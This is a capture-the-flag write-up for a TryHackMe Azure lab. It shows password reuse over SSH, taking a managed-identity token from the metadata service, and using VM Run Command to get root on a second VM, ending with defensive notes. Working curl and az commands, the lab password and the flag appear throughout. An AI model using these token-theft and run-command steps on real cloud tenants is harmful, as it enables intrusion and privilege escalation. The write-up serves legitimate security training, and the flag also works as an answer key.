# TryHackMe: Azure: Hoppity Hop — Writeup

**Platform:** Microsoft Azure (Entra ID tenant THM-B2C, subscription Az-Subs-B2C-1)
**Starting point:** Lab-issued Entra user `usr-<labid>@tryhackmelabs.onmicrosoft.com` + a password found during recon: `WhereIsMyMind$#@!`
**Flag:** `THM{75377005-67c0-4fe1-86ea-ccbbfcd54c7b}`

---

## Attack Path Summary

```
Entra user (read-only view)
   └─> leaked password reused as VM local admin → SSH azureuser@LinuxVM
         └─> LinuxVM system-assigned Managed Identity → IMDS token (ARM)
               └─> MI holds Virtual Machine Contributor on LinuxVM1
                     └─> Run Command (RunShellScript) as root → /home/tyler/flag.txt
```

---

## 1. Enumeration as the Entra User

Signed into the Azure Portal with the lab credentials and opened **Cloud Shell (Bash)**.

Resources visible in `rg-<labid>` (East US):

| Resource | Type |
|---|---|
| LinuxVM / LinuxVM1 | Virtual machines |
| LinuxVM*PublicIP | Public IPs |
| LinuxVM*VMNic / VNET / NSG | Networking |

Permission checks all came back empty — the user has no visible direct role assignments and no group memberships:

```bash
az role assignment list --all --assignee $(az ad signed-in-user show --query id -o tsv) -o table
az role assignment list -g rg-<labid> --include-inherited -o table
az rest --method GET --url "https://graph.microsoft.com/v1.0/me/memberOf"
```

> Note: `az ad signed-in-user list-member-of` isn't available in the Cloud Shell CLI version; the Graph `/me/memberOf` call is the fallback.

VM details were readable, though:

```bash
az vm list -g rg-<labid> -d --query "[].{name:name,admin:osProfile.adminUsername,pubIP:publicIps,privIP:privateIps,identity:identity.type}" -o table
```

| Name | Admin | Identity |
|---|---|---|
| LinuxVM | azureuser | **SystemAssigned** |
| LinuxVM1 | tyler | — |

Key findings: admin usernames leak via the VM `osProfile`, and LinuxVM carries a Managed Identity.

## 2. Initial Access — Password Reuse over SSH

- `ssh tyler@<LinuxVM1 IP>` with the leaked password → **denied**.
- `ssh azureuser@<LinuxVM IP>` with the leaked password → **success**.

The recon password was the local admin password on LinuxVM (password auth enabled on a public IP).

## 3. Managed Identity Token from IMDS

From inside LinuxVM, request an ARM token for the VM's identity and grab the subscription ID:

```bash
TOKEN=$(curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])')
SUB=$(curl -s -H "Metadata: true" "http://169.254.169.254/metadata/instance/compute/subscriptionId?api-version=2021-02-01&format=text")
```

Resources visible to the MI:

```bash
curl -s -H "Authorization: Bearer $TOKEN" "https://management.azure.com/subscriptions/$SUB/resources?api-version=2021-04-01" | python3 -m json.tool | grep -E '"(name|type)"'
```

Same VM set, plus `LinuxVM1/CustomScriptExtension` — a hint that LinuxVM1 is the next hop.

## 4. Checking the MI's Rights on LinuxVM1

```bash
curl -s -H "Authorization: Bearer $TOKEN" "https://management.azure.com/subscriptions/$SUB/resourceGroups/rg-<labid>/providers/Microsoft.Compute/virtualMachines/LinuxVM1/providers/Microsoft.Authorization/permissions?api-version=2022-04-01" | python3 -m json.tool
```

The action list matches the built-in **Virtual Machine Contributor** role — notably `Microsoft.Compute/virtualMachines/*`, which includes `runCommand/action`.

## 5. Lateral Movement — Run Command on LinuxVM1

Run Command executes as **root** via the VM agent; the API is async, so capture the `Azure-AsyncOperation` header:

```bash
ASYNC=$(curl -s -D - -o /dev/null -X POST -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  "https://management.azure.com/subscriptions/$SUB/resourceGroups/rg-<labid>/providers/Microsoft.Compute/virtualMachines/LinuxVM1/runCommand?api-version=2023-03-01" \
  -d '{"commandId":"RunShellScript","script":["id; find / -iname \"*flag*\" -type f 2>/dev/null | grep -v -E \"^/(proc|sys|usr)\"; cat /home/*/*.txt /root/*.txt 2>/dev/null"]}' \
  | grep -i azure-asyncoperation | awk '{print $2}' | tr -d '\r')
```

Poll for output (~30 s):

```bash
curl -s -H "Authorization: Bearer $TOKEN" "$ASYNC" | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d.get("status"));[print(v.get("message","")) for v in d.get("properties",{}).get("output",{}).get("value",[])]'
```

Output:

```
uid=0(root) gid=0(root) groups=0(root)
/home/tyler/flag.txt
THM{75377005-67c0-4fe1-86ea-ccbbfcd54c7b}
```

---

## Takeaways / Defensive Notes

- **Credential reuse:** a leaked password worked as a VM local admin. Disable SSH password auth; use keys or Entra ID login for Linux VMs.
- **Public SSH exposure:** NSGs allowed 22/tcp from the internet — use Bastion / JIT access.
- **Over-privileged Managed Identity:** a workload identity holding VM Contributor over *another* VM turns one compromised box into root on the next. Scope MI roles to what the workload actually needs.
- **Run Command = root:** anyone with `virtualMachines/runCommand/action` effectively has root/SYSTEM on the VM. Monitor `Microsoft.Compute/virtualMachines/runCommand/action` in the Activity Log.
- **Metadata leakage:** reader access exposes admin usernames via `osProfile`, enabling targeted spraying.
